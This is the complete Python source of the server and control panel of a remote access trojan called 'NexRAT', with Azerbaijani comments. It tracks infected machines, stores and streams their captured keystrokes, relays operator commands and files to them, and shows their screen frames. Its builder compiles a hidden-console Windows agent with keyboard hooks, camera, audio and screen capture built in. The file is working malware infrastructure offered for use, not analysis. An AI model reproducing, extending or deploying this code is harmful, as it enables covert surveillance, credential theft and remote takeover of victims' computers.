"""
NexRAT - Server / Panel
Ise salma: python app.py
"""
import os
import sqlite3
import subprocess
import sys
import threading
import time
import uuid
from functools import wraps

from flask import Flask, jsonify, redirect, render_template, request, send_file, session, url_for
from flask_socketio import SocketIO, emit, join_room

# =================== KONFIGURASIYA - BURANI DEYIS ===================
PANEL_USER = "admin"
PANEL_PASS = "nexrat2026"          # <-- GUCLU SIFRE YAZ
AGENT_KEY = "1234tural"  # <-- UZUN TESADUFI ACAR YAZ
HOST = "0.0.0.0"
PORT = 8000
# ====================================================================

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH = os.path.join(BASE_DIR, "nexrat.db")

ROOT_DIR = os.path.dirname(BASE_DIR)
AGENT_DIR = os.path.join(ROOT_DIR, "agent")
AGENT_CONFIG = os.path.join(AGENT_DIR, "config.py")
DIST_DIR = os.path.join(ROOT_DIR, "dist")
BUILD_DIR = os.path.join(ROOT_DIR, "build")
SPEC_DIR = os.path.join(ROOT_DIR, "builder")
JOBS = {}
BUILD_LOCK = threading.Lock()


def _secret():
    path = os.path.join(BASE_DIR, ".secret")
    if os.path.exists(path):
        with open(path) as f:
            return f.read().strip()
    val = os.urandom(32).hex()
    with open(path, "w") as f:
        f.write(val)
    return val


app = Flask(__name__)
app.config["SECRET_KEY"] = _secret()
app.config["MAX_CONTENT_LENGTH"] = 128 * 1024 * 1024

socketio = SocketIO(app, async_mode="threading", cors_allowed_origins="*",
                    max_http_buffer_size=128 * 1024 * 1024,
                    ping_interval=20, ping_timeout=60)

agent_sids = {}
pending = {}
_db_lock = threading.Lock()

SCHEMA = """
CREATE TABLE IF NOT EXISTS agents (
    hwid TEXT PRIMARY KEY, hostname TEXT, username TEXT, os TEXT, arch TEXT,
    ip TEXT, first_seen REAL, last_seen REAL, online INTEGER DEFAULT 0, note TEXT DEFAULT ''
);
CREATE TABLE IF NOT EXISTS keylogs (
    id INTEGER PRIMARY KEY AUTOINCREMENT, hwid TEXT, ts REAL, text TEXT
);
CREATE INDEX IF NOT EXISTS idx_kl ON keylogs(hwid, ts);
"""


# ------------------------------- DB -------------------------------
def _con():
    c = sqlite3.connect(DB_PATH, timeout=15)
    c.row_factory = sqlite3.Row
    return c


def _exec(sql, params=(), fetch=False, one=False):
    with _db_lock:
        c = _con()
        try:
            cur = c.execute(sql, params)
            c.commit()
            if fetch:
                rows = [dict(r) for r in cur.fetchall()]
                return (rows[0] if rows else None) if one else rows
            return cur.lastrowid
        finally:
            c.close()


def init_db():
    c = _con()
    try:
        c.executescript(SCHEMA)
        c.commit()
    finally:
        c.close()


def upsert_agent(i):
    now = time.time()
    _exec("""INSERT INTO agents (hwid,hostname,username,os,arch,ip,first_seen,last_seen,online)
             VALUES (?,?,?,?,?,?,?,?,1)
             ON CONFLICT(hwid) DO UPDATE SET hostname=excluded.hostname,
             username=excluded.username, os=excluded.os, arch=excluded.arch,
             ip=excluded.ip, last_seen=excluded.last_seen, online=1""",
          (i["hwid"], i.get("hostname"), i.get("username"), i.get("os"),
           i.get("arch"), i.get("ip"), now, now))


init_db()


# ------------------------------ AUTH ------------------------------
def login_required(fn):
    @wraps(fn)
    def w(*a, **kw):
        if not session.get("user"):
            if request.path.startswith("/api/"):
                return jsonify({"error": "auth"}), 401
            return redirect(url_for("login"))
        return fn(*a, **kw)
    return w


@app.route("/login", methods=["GET", "POST"])
def login():
    error = None
    if request.method == "POST":
        if request.form.get("user") == PANEL_USER and request.form.get("pass") == PANEL_PASS:
            session["user"] = PANEL_USER
            session.permanent = True
            return redirect(url_for("panel"))
        error = "Yanlis istifadeci adi ve ya sifre"
    return render_template("login.html", error=error)


@app.route("/logout")
def logout():
    session.clear()
    return redirect(url_for("login"))


@app.route("/")
@login_required
def panel():
    return render_template("panel.html")


@app.route("/api/agents")
@login_required
def api_agents():
    return jsonify(_exec("SELECT * FROM agents ORDER BY online DESC, last_seen DESC", fetch=True))


@app.route("/api/agent/<hwid>", methods=["DELETE"])
@login_required
def api_del(hwid):
    _exec("DELETE FROM agents WHERE hwid=?", (hwid,))
    _exec("DELETE FROM keylogs WHERE hwid=?", (hwid,))
    socketio.emit("agent_removed", {"hwid": hwid}, to="panel")
    return jsonify({"ok": True})


@app.route("/api/agent/<hwid>/note", methods=["POST"])
@login_required
def api_note(hwid):
    _exec("UPDATE agents SET note=? WHERE hwid=?", ((request.json or {}).get("note", ""), hwid))
    return jsonify({"ok": True})


@app.route("/api/keylog/<hwid>")
@login_required
def api_keylog(hwid):
    rows = _exec("SELECT ts,text FROM keylogs WHERE hwid=? ORDER BY id DESC LIMIT 500",
                 (hwid,), fetch=True)
    return jsonify(list(reversed(rows)))


# --------------------------- PANEL SOCKET ---------------------------
@socketio.on("connect")
def p_connect(auth=None):
    if not session.get("user"):
        return False
    join_room("panel")
    emit("agents", _exec("SELECT * FROM agents ORDER BY online DESC", fetch=True))


@socketio.on("cmd")
def p_cmd(data):
    hwid, cmd = data.get("hwid"), data.get("cmd")
    cid = data.get("cmd_id") or uuid.uuid4().hex
    sid = agent_sids.get(hwid)
    if not sid:
        emit("result", {"cmd_id": cid, "ok": False, "error": "Agent offline"})
        return
    pending[cid] = request.sid
    socketio.emit("cmd", {"cmd": cmd, "args": data.get("args") or {}, "cmd_id": cid},
                  to=sid, namespace="/agent")


@socketio.on("upload_chunk")
def p_upload(data):
    sid = agent_sids.get(data.get("hwid"))
    if sid:
        socketio.emit("upload_chunk", data, to=sid, namespace="/agent")


# --------------------------- AGENT SOCKET ---------------------------
@socketio.on("connect", namespace="/agent")
def a_connect(auth=None):
    if not auth or auth.get("key") != AGENT_KEY:
        return False
    join_room("agents")


@socketio.on("register", namespace="/agent")
def a_register(info):
    info["ip"] = request.remote_addr
    agent_sids[info["hwid"]] = request.sid
    upsert_agent(info)
    socketio.emit("agent_online", info, to="panel")
    emit("registered", {"ok": True})


@socketio.on("result", namespace="/agent")
def a_result(data):
    if data.get("hwid"):
        _exec("UPDATE agents SET online=1, last_seen=? WHERE hwid=?",
              (time.time(), data["hwid"]))
    sid = pending.pop(data.get("cmd_id"), None)
    if sid:
        socketio.emit("result", data, to=sid)


@socketio.on("frame", namespace="/agent")
def a_frame(data):
    socketio.emit("frame", data, to="panel")


@socketio.on("keylog", namespace="/agent")
def a_keylog(data):
    text = data.get("text") or ""
    if not text:
        return
    _exec("INSERT INTO keylogs (hwid, ts, text) VALUES (?,?,?)",
          (data.get("hwid"), time.time(), text))
    socketio.emit("keylog", data, to="panel")


@socketio.on("file_chunk", namespace="/agent")
def a_chunk(data):
    sid = pending.get(data.get("cmd_id"))
    if sid:
        socketio.emit("file_chunk", data, to=sid)


@socketio.on("disconnect", namespace="/agent")
def a_disc():
    hwid = next((h for h, s in agent_sids.items() if s == request.sid), None)
    if hwid:
        agent_sids.pop(hwid, None)
        _exec("UPDATE agents SET online=0 WHERE hwid=?", (hwid,))
        socketio.emit("agent_offline", {"hwid": hwid}, to="panel")



# ----------------------------- BUILDER -----------------------------
@app.route("/builder")
@login_required
def builder_page():
    return render_template("builder.html")


@app.route("/api/buildinfo")
@login_required
def api_buildinfo():
    host, port = "192.168.1.76", "8000"
    try:
        with open(AGENT_CONFIG, encoding="utf-8") as f:
            for line in f:
                if line.strip().startswith("SERVER_URL"):
                    body = line.split("=", 1)[1].strip().strip('"').split("://", 1)[-1]
                    if ":" in body:
                        host, port = body.rsplit(":", 1)
                    else:
                        host = body
                    break
    except Exception:
        pass
    return jsonify({"host": host, "port": port, "key": AGENT_KEY})


def _build_worker(job_id, host, port, key, name):
    job = JOBS[job_id]
    try:
        with open(AGENT_CONFIG, "w", encoding="utf-8") as f:
            f.write('SERVER_URL = "http://%s:%s"\n' % (host, port))
            f.write('AGENT_KEY = "%s"\n' % key)
            f.write("RECONNECT_DELAY = 10\nKEYLOG_FLUSH = 5\n")
        job["log"].append("[+] config.py yazildi: http://%s:%s" % (host, port))

        cmd = [sys.executable, "-m", "PyInstaller", "--noconfirm", "--clean", "--onefile",
               "--noconsole", "--name", name, "--distpath", DIST_DIR, "--workpath", BUILD_DIR,
               "--specpath", SPEC_DIR, "--paths", AGENT_DIR,
               "--hidden-import", "pynput.keyboard._win32",
               "--hidden-import", "pynput.mouse._win32",
               "--hidden-import", "sounddevice", "--hidden-import", "cv2",
               "--hidden-import", "mss",
               "--collect-submodules", "engineio", "--collect-submodules", "socketio",
               os.path.join(AGENT_DIR, "agent.py")]
        job["log"].append("[*] PyInstaller baslayir...")
        p = subprocess.Popen(cmd, cwd=AGENT_DIR, stdout=subprocess.PIPE,
                             stderr=subprocess.STDOUT, text=True, bufsize=1)
        for line in p.stdout:
            job["log"].append(line.rstrip())
        p.wait()

        exe = os.path.join(DIST_DIR, name + ".exe")
        if p.returncode == 0 and os.path.exists(exe):
            job["state"] = "done"
            job["exe"] = name + ".exe"
            job["log"].append("[+] HAZIR: " + exe)
        else:
            job["state"] = "error"
            job["log"].append("[-] Build ugursuz, kod %s" % p.returncode)
    except Exception as e:
        job["state"] = "error"
        job["log"].append("[-] " + repr(e))
    finally:
        BUILD_LOCK.release()


@app.route("/builder/start", methods=["POST"])
@login_required
def builder_start():
    if not BUILD_LOCK.acquire(blocking=False):
        return jsonify({"error": "Artiq build gedir, gozle"}), 409
    host = (request.form.get("host") or "").strip()
    port = (request.form.get("port") or "8000").strip()
    key = (request.form.get("key") or "").strip()
    raw = request.form.get("name") or "NexAgent"
    name = "".join(c for c in raw if c.isalnum() or c in "_-") or "NexAgent"
    if not host or not port.isdigit() or not key:
        BUILD_LOCK.release()
        return jsonify({"error": "host / port / key bos ola bilmez"}), 400
    job_id = uuid.uuid4().hex[:12]
    JOBS[job_id] = {"state": "running", "exe": None,
                    "log": ["[*] Basladi: %s:%s -> %s" % (host, port, name)]}
    threading.Thread(target=_build_worker, args=(job_id, host, port, key, name), daemon=True).start()
    return jsonify({"id": job_id})


@app.route("/builder/status/<job_id>")
@login_required
def builder_status(job_id):
    return jsonify(JOBS.get(job_id) or {"state": "error", "log": ["job yoxdur"], "exe": None})


@app.route("/builder/download/<name>")
@login_required
def builder_download(name):
    path = os.path.join(DIST_DIR, os.path.basename(name))
    if not os.path.exists(path):
        return "Fayl yoxdur", 404
    return send_file(path, as_attachment=True)


@app.route("/builder/recent")
@login_required
def builder_recent():
    out = []
    if os.path.isdir(DIST_DIR):
        files = sorted(os.listdir(DIST_DIR),
                       key=lambda x: os.path.getmtime(os.path.join(DIST_DIR, x)), reverse=True)
        for f in files[:10]:
            if f.lower().endswith(".exe"):
                out.append({"name": f,
                            "size": round(os.path.getsize(os.path.join(DIST_DIR, f)) / 1048576, 2)})
    return jsonify(out)


if __name__ == "__main__":
    print("=" * 46)
    print(f"  Panel: http://127.0.0.1:{PORT}")
    print(f"  Login: {PANEL_USER} / {PANEL_PASS}")
    print("=" * 46)
    socketio.run(app, host=HOST, port=PORT, allow_unsafe_werkzeug=True)